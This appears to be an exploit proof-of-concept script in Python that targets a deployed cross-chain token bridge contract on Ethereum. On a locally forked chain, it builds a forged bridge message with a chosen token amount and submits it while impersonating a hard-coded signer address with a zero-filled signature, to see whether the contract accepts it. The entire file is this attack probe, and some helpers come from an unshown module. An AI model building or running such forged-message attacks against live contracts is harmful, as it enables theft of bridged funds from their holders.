import sys,re,json,os
from ba1 import *; import pyrevm
from eth_account import Account
NB=26718400; T0=int(rpc('eth_getBlockByNumber',[hex(NB),False])['timestamp'],16)
rec=lambda i:int.from_bytes(k(bytes.fromhex(i)+(B+3).to_bytes(32,'big')),'big')
print('record slot',hex(rec('ef12f51ab60f043cf6b794ea5c1c3e33d62718333995aaa0cc3d41f8d1d7cda3')))
OFT=bytes.fromhex('6434e57e8d12b92bb4d0b1efb3274748b75196ea'); PEER=bytes.fromhex('a551def8a44ea423caa58da45b3f5764004286ea')
AMT=int(os.environ.get('AMT','5000000')); H=hdr(int(os.environ.get("NONCE","999")),30184,PEER,30101,OFT); P=bytes.fromhex(A[2:]).rjust(32,b'\0')+AMT.to_bytes(8,'big')
HELP='0x2853d8ddabf1d172104447942448c6a23762bb43'
r=rpc('eth_call',[{'to':HELP,'data':'0x54be1ad6'+encode(['bytes','bytes','address','uint32'],[H,P,A,30101]).hex()},hex(NB)]); W=[r[2+64*i:66+64*i] for i in range(9)]; print('id',W[0],'guid',W[1],'hash',W[2])
SIGNER='0x90d451015ee4f4e5759618a5c97d1ecabcff7b0f'
v=pyrevm.EVM(fork_url='http://127.0.0.1:8546/s4338',fork_block=hex(NB),tracing=True); v.set_block_env(pyrevm.BlockEnv(number=NB,timestamp=T0,basefee=0,gas_limit=60000000))
arg=[int(x,0) for x in os.environ.get('ARGS','1,1,0,0,0').split(',')]
if arg[2]==0: arg[2]=T0+3600
def data(sig): return bytes.fromhex('5043d3ea')+encode(['bytes','bytes','uint256','uint256','uint256','uint256','uint256','bytes'],[H,P]+arg+[sig])
def call(fr,sig,q=True):
    try:return 'ok',bytes(v.message_call(caller=fr,to=A,calldata=data(sig),gas=9000000,is_static=q)).hex()
    except Exception as x:return 'REVERT',re.sub(r'(?:00){8,}','..',str(x))[-300:]
print('RESULT',call(SIGNER,bytes(65),False),file=sys.stderr)
